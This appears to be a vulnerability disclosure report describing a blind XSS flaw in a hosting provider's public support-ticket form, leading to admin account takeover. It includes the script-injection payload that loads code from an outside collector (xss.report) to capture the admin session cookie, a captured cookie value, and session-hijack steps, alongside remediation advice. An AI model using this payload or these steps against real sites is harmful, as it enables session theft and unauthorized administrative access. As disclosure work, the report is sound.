## Title
Blind XSS - ZAP Hosting

## Description
**Affected URL:** https://contact.pwnedbox.site/

**Affected Parameter / Field:** `Your name (optional)`, `Subject`, and `Your message` (Create Ticket via Mail Form)  

**Vulnerability Type:** Blind Cross-Site Scripting (Blind XSS) -> Admin Account Takeover

A **Blind Cross-Site Scripting (XSS)** vulnerability exists across multiple input fields (**Your name (optional)**, **Subject**, and **Your message**) of the public ticket submission modal (**Create ticket via mail**) on ZAP Hosting (`https://contact[.]pwnedbox.site/`). User-supplied input submitted when creating a ticket is stored in the backend database and rendered unescaped inside both the **Support Admin Panel** (`/index.php?view=admin`) and the individual ticket view (`/index.php?view=ticket&id=<ID>`).

Because the `PHPSESSID` session cookie lacks the `HttpOnly` flag and the application fails to sanitize HTML tags or enforce a Content Security Policy, an unauthenticated attacker can inject an external script payload (`<script src=...>`) that executes automatically when a support administrator opens the admin panel or views the ticket—exfiltrating the administrator's session cookie and enabling **full administrative account takeover**.

## Steps to Reproduce
1. Navigate to `https://contact.pwnedbox.site/`, open the **Create ticket via mail** modal, enter `'"><script src="https://xss[.]report/c/{account_name}"></script>` into **Your name (optional)**, **Subject**, and **Your message**, fill in **Your E-Mail**, complete the captcha, and click **Submit**.
2. Log in to the **Support Admin Panel** (`https://contact[.]pwnedbox.site/index.php?view=admin`) and open the submitted ticket (`/index.php?view=ticket&id=8`).
3. Observe on `xss[.]report` that the Blind XSS callback fires immediately, capturing the admin URL, screenshot, and non-`HttpOnly` `PHPSESSID` cookie (`dfe7ee55f331dd63ae8b005d3cfae977`).
4. In an unauthenticated browser session on `https://contact[.]pwnedbox.site/`, replace the `PHPSESSID` cookie value via DevTools (`Application -> Cookies`) with the captured admin `PHPSESSID` and navigate to `https://contact[.]pwnedbox.site/index.php?view=admin` to confirm full administrative access.

## POC (Proof of Concept)
**1. Submit support ticket modal with payload in input fields on https://contact.pwnedbox.site/**

<img width="1000" height="429" alt="image" src="https://github.com/user-attachments/assets/6e958edd-b47d-40b9-941c-3ea982f28780" />


**2. Log in as admin and view the submitted ticket**

<img width="1000" height="498" alt="image" src="https://github.com/user-attachments/assets/93c3efa4-8165-40b5-8257-ca66ac8af408" />


**3. See that admin's cookie has been captured via xss.report**

<img width="1000" height="514" alt="image" src="https://github.com/user-attachments/assets/05da9be5-b98f-4d3b-95a7-0c5dd2bd5f72" />


**4. Use cookie of admin in normal user's browser session**

<img width="1000" height="471" alt="image" src="https://github.com/user-attachments/assets/c0044d23-f7ba-4220-b7b7-6fb5f9798fb7" />


**5. Observe admin account takeover**

<img width="1000" height="470" alt="image" src="https://github.com/user-attachments/assets/45d67f4a-a9db-4477-ba8e-923f1342d41c" />


## Impact
An unauthenticated external attacker can achieve **full administrative account takeover** simply by submitting a public support ticket—without even requiring the administrator to open the individual ticket, since the payload triggers directly inside the **All Support Tickets** list on `/index.php?view=admin`. Successful exploitation allows an attacker to:
* Steal active administrator session cookies (`PHPSESSID`) and hijack privileged Support Admin Panel sessions.
* View, modify, or manage all confidential customer support tickets, IP addresses, and user data.
* Deface the website or pivot to further server-side attacks from the authenticated admin panel.

## Remediation
* **Context-Aware Output Encoding:** Encode all user-supplied ticket fields (`Your name`, `Subject`, `Your message`, `Your E-Mail`, etc.) using HTML entity encoding (`<` to `&lt;`, `>` to `&gt;`, `"` to `&quot;`, `'` to `&#x27;`) before rendering them inside `/index.php?view=admin` and `/index.php?view=ticket`.
* **Set `HttpOnly` and `Secure` Cookie Flags:** Configure the `PHPSESSID` session cookie with `HttpOnly`, `Secure`, and `SameSite=Strict` (or `Lax`) attributes so sensitive session tokens cannot be read via `document.cookie`.
* **Implement Content Security Policy (CSP):** Configure a strict `Content-Security-Policy` HTTP response header (e.g., `default-src 'self'; script-src 'self'`) to block unauthorized external script domains and inline JavaScript execution.
